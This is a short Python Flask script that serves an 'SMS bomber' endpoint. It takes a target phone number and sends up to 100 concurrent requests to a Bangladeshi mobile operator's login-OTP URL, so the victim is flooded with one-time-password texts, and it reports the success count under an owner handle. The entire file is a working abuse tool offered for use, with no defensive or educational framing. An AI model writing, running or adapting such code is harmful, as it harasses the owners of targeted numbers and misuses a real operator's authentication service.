import requests
import asyncio
import aiohttp
from flask import Flask, request, jsonify

app = Flask(__name__)

OWNER = "@sunny7695"

async def send_otp(session, phone):
    if phone.startswith("0"):
        phone = phone[1:]
        
    url = "https://smart1216.robi.com.bd/robi_sivr/public/login/phone"
    payload = {"cli": phone}
    headers = {
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Linux; Android 11)",
        "Origin": "https://smart1216.robi.com.bd",
        "Referer": "https://smart1216.robi.com.bd/robi_sivr/public/login"
    }

    try:
        async with session.post(url, json=payload, headers=headers, timeout=10) as response:
            data = await response.json()
            return data.get("errorCode") == 1000
    except:
        return False

@app.route('/robi', methods=['GET'])
def robi_api():
    target = request.args.get('num')
    amount = request.args.get('amount', default=1, type=int)
    
    if not target or len(target) != 11:
        return jsonify({"status": "failed", "msg": "Invalid number"}), 400

    if amount > 100:
        amount = 100

    return asyncio.run(handle_requests(target, amount))

async def handle_requests(target, amount):
    async with aiohttp.ClientSession() as session:
        tasks = [send_otp(session, target) for _ in range(amount)]
        results = await asyncio.gather(*tasks)
        success_count = sum(results)
        
        return jsonify({
            "status": "success" if success_count > 0 else "failed",
            "target": target,
            "sent_amount": success_count,
            "requested": amount,
            "owner": OWNER
        })

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080)
